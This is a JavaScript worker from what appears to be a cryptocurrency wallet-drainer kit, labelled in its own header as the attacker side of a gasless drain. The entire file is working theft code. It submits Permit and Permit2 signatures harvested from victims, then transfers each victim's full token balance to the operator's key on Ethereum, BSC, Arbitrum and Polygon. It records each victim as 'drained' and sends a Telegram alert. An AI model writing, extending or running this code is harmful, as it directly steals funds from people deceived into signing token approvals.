/**
 * WORKER: Permit Executor — Submits stored Permit/Permit2 signatures
 * HIGH confidence — Executes the attacker side of gasless drain.
 */
require("dotenv").config();
const mongoose = require("mongoose");
mongoose.connect(process.env.MONGODB_URI || "mongodb://127.0.0.1:27017/angelferno")
  .catch(err => { console.error("[worker] MongoDB connection failed:", err.message); process.exit(1); });

const { Worker } = require("bullmq");
const { ethers } = require("ethers");
const Victim = require("../models/Victim");
const { notifyDrainSuccess } = require("../utils/telegram-notify");

const _redisUrl = new URL(process.env.REDIS_URL || "redis://localhost:6379");
const _redisConn = { host: _redisUrl.hostname, port: parseInt(_redisUrl.port) || 6379 };
const OPERATOR_KEY = process.env.OPERATOR_PRIVATE_KEY;
const PERMIT2_ADDRESS = "0x000000000022D473030F116dDEE9F6B43aC78BA3";

const RPC_MAP = {
  1:     process.env.RPC_ETH     || "https://eth.llamarpc.com",
  56:    process.env.RPC_BSC     || "https://bsc-dataseed.binance.org",
  42161: process.env.RPC_ARB     || "https://arb1.arbitrum.io/rpc",
  137:   process.env.RPC_POLYGON || "https://polygon-rpc.com"
};

const permitExecutor = new Worker("permit-execute", async (job) => {
  const { victim_id, wallet_address, signature, type, typed_data, chain_id } = job.data;

  const rpc = RPC_MAP[chain_id];
  if (!rpc) throw new Error(`No RPC for chain ${chain_id}`);

  const provider = new ethers.JsonRpcProvider(rpc);
  const signer = new ethers.Wallet(OPERATOR_KEY, provider);
  const { v, r, s } = ethers.Signature.from(signature);

  if (type === "permit") {
    const msg = typed_data.message;
    const tokenAddr = typed_data.domain.verifyingContract;

    const token = new ethers.Contract(tokenAddr, [
      "function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s)",
      "function transferFrom(address from, address to, uint256 amount) returns (bool)",
      "function balanceOf(address) view returns (uint256)"
    ], signer);

    await token.permit(msg.owner, msg.spender, msg.value, msg.deadline, v, r, s);
    const balance = await token.balanceOf(wallet_address);
    const tx = await token.transferFrom(wallet_address, signer.address, balance);
    const receipt = await tx.wait();

    await Victim.updateOne({ _id: victim_id }, {
      $set: { status: "drained", drained_at: new Date() },
      $push: { drain_tx_hashes: receipt.hash }
    });

    await notifyDrainSuccess(tokenAddr, balance.toString(), receipt.hash, chain_id);
    return { tx_hash: receipt.hash };
  }

  if (type === "permit2") {
    const permit2 = new ethers.Contract(PERMIT2_ADDRESS, [
      "function permit(address owner, tuple(tuple(address token, uint160 amount, uint48 expiration, uint48 nonce) details, address spender, uint256 sigDeadline) permitSingle, bytes signature)",
      "function transferFrom(address from, address to, uint160 amount, address token)"
    ], signer);

    const msg = typed_data.message;
    await permit2["permit(address,tuple,bytes)"](wallet_address, msg, signature);

    const tokenAddr = msg.details.token;
    const token = new ethers.Contract(tokenAddr, [
      "function balanceOf(address) view returns (uint256)"
    ], provider);
    const balance = await token.balanceOf(wallet_address);

    const tx = await permit2.transferFrom(wallet_address, signer.address, balance, tokenAddr);
    const receipt = await tx.wait();

    await Victim.updateOne({ _id: victim_id }, {
      $set: { status: "drained", drained_at: new Date() },
      $push: { drain_tx_hashes: receipt.hash }
    });

    await notifyDrainSuccess(tokenAddr, balance.toString(), receipt.hash, chain_id);
    return { tx_hash: receipt.hash };
  }

  throw new Error(`Unknown signature type: ${type}`);
}, {
  connection: _redisConn,
  concurrency: 3
});

permitExecutor.on("failed", (job, err) => {
  console.error(`[permit-executor] Job ${job.id} failed: ${err.message}`);
});

module.exports = permitExecutor;
